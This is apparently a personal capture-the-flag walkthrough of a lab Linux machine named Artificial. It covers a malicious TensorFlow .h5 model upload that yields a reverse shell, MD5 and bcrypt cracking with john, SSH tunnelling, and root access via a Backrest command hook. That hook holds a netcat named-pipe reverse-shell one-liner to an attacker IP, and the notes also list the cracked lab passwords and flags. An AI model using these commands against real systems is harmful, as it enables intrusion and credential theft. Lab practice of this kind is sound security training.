# Enumeration

| Property              | Value        |
| --------------------- | ------------ |
| IP                    | 10.10.11.74  |
| OS family             | Linux        |
| Ports                 | 22,80        |
| Domain                |              |
| Hostname              |              |
| Web server            | nginx/1.18.0 |
| Web server language   |              |
| Web server frameworks |              |

## Foothold
Initial enumeration
- Interesting ports: 22,80

SSH
- Found OpenSSH 8.1p2, which might be vulnerable to CVE-2024-6387. PoC here in case other attacks don't work out: https://github.com/Karmakstylez/CVE-2024-6387

HTTP
- Add artificial.htb to /etc/hosts
- It's a site for ML model building, testing, running, etc.
- The site lets you register
- upload_model asks for a .h5 file -> Google for H5 RCE PoC and find https://github.com/Splinter0/tensorflow-rce
	- Exploited this in the end by running their Docker container on my Windows host, not in VM where AVX instructions are not passed through
	- Upload the reverse shell model (revy.h5) to get a shell as `app`

Commands
```bash
nmapy $ip
feroxbuster --url http://artificial.htb/ -w $DIRBBIG -x py,txt -d 2 -b 'session=eyJ1c2VyX2lkIjo3LCJ1c2VybmFtZSI6ImR1bmNhbiJ9.aJowGw.cVSsNdTWYBAH-wMgsQ9h975jOCU'  # Only finds known ones, like upload_model

# Copy their Dockerfile commands to install the old tensorflow version
curl -k -LO https://files.pythonhosted.org/packages/65/ad/4e090ca3b4de53404df9d1247c8a371346737862cfe539e7516fd23149a4/tensorflow_cpu-2.13.1-cp38-cp38-manylinux_2_17_x86_64.manylinux2014_x86_64.whl
bin/python3 -m pip install ./tensorflow_cpu-2.13.1-cp38-cp38-manylinux_2_17_x86_64.manylinux2014_x86_64.whl  # Not supported on this platform -> will just use their Dockerfile directly instead

# Building tensorflow RCE
docker build -t tensorflow-rce-poc .  # Had to change the last line of the Dockerfile to ENTRYPOINT ["/bin/bash", "-l", "-c"] to enable interacting with it
docker run -it --rm -v "$PWD":/code tensorflow-rce-poc /bin/bash
python3 exploit.py # `import tensorflow` produces "Illegal instruction (core dumped)" -> not sure how to fix this quickly, maybe install an older version of tensorflow-cpu -> try `pip install tensorflow-cpu==1.5`, or maybe on a host with GPU. The alternative is to install tensorflow from source by following the instructions here: https://www.tensorflow.org/install/source
# -> ended up using Docker on my Windows host instead, where it worked nicely to create revy.h5 -> have to click "View predictions" on artificial.htb to run the model

# Logged in as `app`
cat instance/users.db  # /home/app/app/instance  # Finds hashes that look like MD5
john --format=Raw-MD5 --wordlist=/usr/share/wordlists/rockyou.txt user_hashes.txt
 # Finds gael:mattp005numbertwo and royer:marwinnarak043414036
 ssh gael@$ip  # Works with the found password!
```
## Privilege escalation

| Property       | Value                              |
| -------------- | ---------------------------------- |
| Internal ports | 5000,9898                          |
| Processes      |                                    |
| Architecture   |                                    |
| Kernel version | Linux artificial 5.4.0-216-generic |
| OS name        | Ubuntu 20.04.6 LTS                 |
| Mounts         |                                    |
| Hostname       |                                    |
Logged in as `gael`
- Port 5000: just the actual artificial.htb page to which we were redirected from port 80
- Port 9898: The "Backrest" app
	- `ssh -N -L 8089:127.0.0.1:9898 gael@$ip` to access it locally
	- It's version 1.7.2 -> can't easily find an online exploit though
	- Backrest is an open source backup tool that uses `restic` in the background
	- GTFOBins has a `restic` entry
	- Found a backrest backup file containing a Bcrypt-hashed password, which we can crack to obtain `backrest_root`:`!@#$%^`
	- The Backrest UI has functionality to add a (backup) plan -> can configure a command hook
		- Create new repository at `local:/tmp/.revy` with password `duncanisgoed`
		- Try to add `rm -f /tmp/f;mknod /tmp/f p;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.16 80 >/tmp/f` as the command hook for every possible trigger -> works to get `root`

Commands
```bash
ls /opt  # Found directory `backrest`
id  # Am in group "sysadm
find / -iname "*backrest*" 2>/dev/null  # Also finds /usr/local/bin/backrest and /var/backups/backrest_backup.tar.gz
tar xvf backrest_backup.tar.gz  # Gets us the contents of jwt_secret, .config/backrest/config.json, and ./processlogs/backrest.log
cat .config/backrest/config.json  # backrest_root:JDJhJDEwJGNWR0l5OVZNWFFkMGdNNWdpbkNtamVpMmtaUi9BQ01Na1Nzc3BiUnV0WVA1OEVCWnovMFFP -> password is in bcrypt, but it's 80 characters -> looks like Base64 so decode it first
echo 'JDJhJDEwJGNWR0l5OVZNWFFkMGdNNWdpbkNtamVpMmtaUi9BQ01Na1Nzc3BiUnV0WVA1OEVCWnovMFFP' | base64 -d
echo 'backrest_root:$2a$10$cVGIy9VMXQd0gM5ginCmjei2kZR/ACMMkSsspbRutYP58EBZz/0QO' > backrest_root_hash.txt
john backrest_root_hash.txt # Accidentalyl didn't use rockyou, but it says it found !@#$%^ as the password -> works lol
```
# Data
Users

| Username | Password               | Hash | Email | Comments |
| -------- | ---------------------- | ---- | ----- | -------- |
| gael     | `mattp005numbertwo`    |      |       |          |
| royer    | `marwinnarak043414036` |      |       |          |
|          |                        |      |       |          |

Database tables for database `placeholder`

| Table | Columns |
| ----- | ------- |
|       |         |

# Exploitation commands
```bash
```

# Flags

| user.txt | 3f17c2d55118dba66c6286fc79fbdaed |
| -------- | -------------------------------- |
| root.txt | fa0b952d63d9e608e132cc8e358bff1d |
# Lessons learned
Credential gathering
- When you find a base64-encoded string, don't assume it's actually the password, especially if you have information telling you it should be a hash -> decode it if it looks a bit like Base64 just to make sure it is or isn't
